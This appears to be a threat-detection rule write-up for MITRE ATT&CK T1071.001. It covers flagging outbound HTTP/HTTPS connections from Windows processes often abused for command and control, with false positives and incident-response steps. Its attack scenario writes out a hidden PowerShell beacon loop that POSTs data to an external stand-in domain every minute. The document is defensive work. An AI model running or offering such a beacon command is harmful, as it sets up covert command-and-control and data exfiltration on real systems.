# T1071.001 — Suspicious Process Initiating Outbound Web Connection

| Field | Value |
|-------|-------|
| **Technique** | [T1071.001](https://attack.mitre.org/techniques/T1071/001/) |
| **Tactic** | Command and Control |
| **Severity** | Medium |
| **Author** | Sahil Singhi |
| **Status** | Experimental |
| **Log Source** | Sysmon EventID 3 (network_connection) |

## Detection Logic

This rule detects outbound HTTP/HTTPS connections (ports 80, 443, 8080, 8443) initiated by processes that are commonly abused for C2 communication: `powershell.exe`, `mshta.exe`, `regsvr32.exe`, `rundll32.exe`, `certutil.exe`, `wscript.exe`, and `cscript.exe`. While these processes can legitimately access the web, doing so directly (rather than through a browser or business application) is unusual and often indicates a C2 channel.

Requires Sysmon with network connection logging (EventID 3) enabled and the `Initiated: true` flag to capture outbound connections only.

## Attack Scenario

A Cobalt Strike beacon embedded in a macro-delivered payload uses PowerShell to communicate with its C2 server over HTTPS:
```
powershell.exe -w hidden -c "while($true){ $response = Invoke-WebRequest -Uri 'https://update-cdn.randomdomain.net/check' -Method POST -Body $data; Start-Sleep -Seconds 60 }"
```
The beacon checks in every 60 seconds with the C2, blending in with regular web traffic. The Sysmon EventID 3 shows `powershell.exe` initiating an HTTPS connection to an unusual external domain.

## False Positives

- **PowerShell administrative scripts**: Scripts that download updates, patches, or content from the internet. Whitelist known-good destination domains/IPs.
- **certutil.exe**: Legitimate certificate operations involve OCSP/CRL checks over HTTP. These are common and expected. Whitelist known Microsoft CA endpoints.
- **Windows Update**: Some update mechanisms use these processes. Identify and whitelist Microsoft update infrastructure IP ranges.

**Tuning tip**: Add an allowlist filter for known-good destination domains (Microsoft, Windows Update, CDNs) to significantly reduce false positives. Alert on connections to newly registered domains or IP addresses not in known-good lists.

## Response Actions

1. **Resolve the destination hostname/IP** and check threat intelligence feeds for C2 reputation.
2. **Block the C2 destination** at the proxy or firewall immediately if confirmed malicious.
3. **Kill the PowerShell/script process** to terminate the C2 channel.
4. **Analyze the full HTTP traffic** if available (proxy logs, SSL inspection) for commands sent and data received.
5. **Isolate the endpoint** and begin full IR process.
6. **Pivot to other hosts** that communicated with the same C2 IP/domain.

## References

- [MITRE ATT&CK T1071.001](https://attack.mitre.org/techniques/T1071/001/)
- [Sysmon documentation](https://docs.microsoft.com/en-us/sysinternals/downloads/sysmon)
- [SigmaHQ: Suspicious process web connection](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/network_connection/net_connection_win_susp_process.yml)
